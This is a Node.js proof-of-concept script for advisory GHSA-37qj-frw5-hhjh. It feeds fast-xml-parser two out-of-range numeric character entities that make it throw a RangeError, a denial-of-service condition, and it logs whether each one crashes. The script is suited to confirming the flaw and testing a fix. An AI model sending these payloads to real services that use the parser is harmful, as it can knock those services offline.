/**
 * PoC: GHSA-37qj-frw5-hhjh — fast-xml-parser RangeError DoS
 * Expected: v5.0.9 uses fromCodePoint — CRASHES on out-of-range entities
 */

const { XMLParser } = require('fast-xml-parser');
const fs = require('fs');
const path = require('path');
const { version } = JSON.parse(fs.readFileSync(path.join(__dirname, 'node_modules', 'fast-xml-parser', 'package.json')));

console.log(`fast-xml-parser v${version}\n`);

const payloads = [
  { label: 'Decimal &#9999999;', xml: '<root>&#9999999;</root>' },
  { label: 'Hex &#xFFFFFF;', xml: '<root>&#xFFFFFF;</root>' },
];

for (const { label, xml } of payloads) {
  const parser = new XMLParser({ htmlEntities: true });
  try {
    const result = parser.parse(xml);
    console.log(`[${label}] OK — parsed to: ${JSON.stringify(result.root)}`);
  } catch (err) {
    console.log(`[${label}] CRASH — ${err.constructor.name}: ${err.message}`);
  }
}
